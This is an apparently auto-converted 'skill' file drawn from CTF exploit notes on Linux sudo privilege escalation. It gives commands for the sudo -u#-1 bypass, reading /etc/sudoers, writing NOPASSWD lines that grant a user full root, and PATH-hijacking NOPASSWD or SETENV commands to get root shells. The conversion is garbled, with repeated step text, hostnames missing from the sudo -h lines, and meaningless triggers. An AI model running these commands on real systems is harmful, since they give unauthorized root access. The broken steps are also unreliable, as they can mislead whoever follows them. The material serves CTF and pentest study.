---
id: challenge-index-49aaa8
name: index (fc161e)
description: GTFOBins provides a wide variety of payloads to privilege escalation. So it's recommended to look for in there.
category: pwn
triggers: [index, general, unknown]
tools: [wget, python, gdb, file, john]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-d056abe18142
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# index

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-d056abe18142.json` (`TECH-A5140F30B99B869E`)
**Source validation:** `imported`

## When to use

- index
- general
- Unknown

## Steps

### 1. Version

If the sudo version <=1.28, try the following command.

```bash
sudo --version
```

### 2. Version (command 2)

If the sudo version <=1.28, try the following command.

```bash
sudo -u#-1 /bin/bash
```

### 3. List Privileges Commands

We may be able to see the commands available as another user. Also we might see from following files. If we find the following result for sudoers, We might be able to get a root shell as follow.

```bash
sudo -l
sudo -ll

# Specify hostname
sudo -h  -l
# Execute via the hostname
sudo -h  /bin/bash
```

### 4. List Privileges Commands (command 2)

We may be able to see the commands available as another user. Also we might see from following files. If we find the following result for sudoers, We might be able to get a root shell as follow.

```bash
cat /etc/sudoers
cat /etc/sudoers.d/usersgroup
```

### 5. List Privileges Commands (command 3)

We may be able to see the commands available as another user. Also we might see from following files. If we find the following result for sudoers, We might be able to get a root shell as follow.

```bash
(ALL, !root) NOPASSWD: /bin/bash
```

### 6. Edit Sudoers

If we have permission to write /etc/sudoers, we can modify this file. Now add the following line to allow us to execute all commands as root. Assume we logged in as john.

```bash
sudo visudo -f /etc/sudoers
```

### 7. Edit Sudoers (command 2)

If we have permission to write /etc/sudoers, we can modify this file. Now add the following line to allow us to execute all commands as root. Assume we logged in as john.

```bash
# Unrestriction
john ALL=(ALL:ALL) ALL
# or
john ALL=(root) NOPASSWD: ALL

# Specific command as root
john ALL=(root) NOPASSWD: /usr/bin/passwd
```

### 8. Command Forgery (NOPASSWD)

If you are allowed to execute some command, you can forge the contents of the command. First off, check the properties. If you can confirm that it can be executed as root without password, create the same named command in the arbitrary folder in which you can write files. Next, change the permission for allowing to execute it. And add the path to the environment. Now execute the command as root.

```bash
sudo -l
(root) NOPASSWD: somecmd
```

### 9. Command Forgery (NOPASSWD) (command 2)

If you are allowed to execute some command, you can forge the contents of the command. First off, check the properties. If you can confirm that it can be executed as root without password, create the same named command in the arbitrary folder in which you can write files. Next, change the permission for allowing to execute it. And add the path to the environment. Now execute the command as root.

```bash
# option 1
echo /bin/sh > /tmp/somecmd
```

### 10. Command Forgery (NOPASSWD) (command 3)

If you are allowed to execute some command, you can forge the contents of the command. First off, check the properties. If you can confirm that it can be executed as root without password, create the same named command in the arbitrary folder in which you can write files. Next, change the permission for allowing to execute it. And add the path to the environment. Now execute the command as root.

```bash
chmod +x /tmp/somecmd
export PATH=/tmp:$PATH
```

### 11. Command Forgery (SETENV, NOPASSWD)

If you found there is a SETENV: in sudoers, you can set the PATH when running the command. As the previous section, prepare the payload. Now run the command as root with setting the PATH.

```bash
sudo -l
(root) SETENV: NOPASSWD: somecmd
```

### 12. Command Forgery (SETENV, NOPASSWD) (command 2)

If you found there is a SETENV: in sudoers, you can set the PATH when running the command. As the previous section, prepare the payload. Now run the command as root with setting the PATH.

```bash
echo '/bin/bash -p' > /tmp/somecmd
chmod +x /tmp/somecmd
```

## Placeholders to review

`ALL`, `NOPASSWD`, `SETENV`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
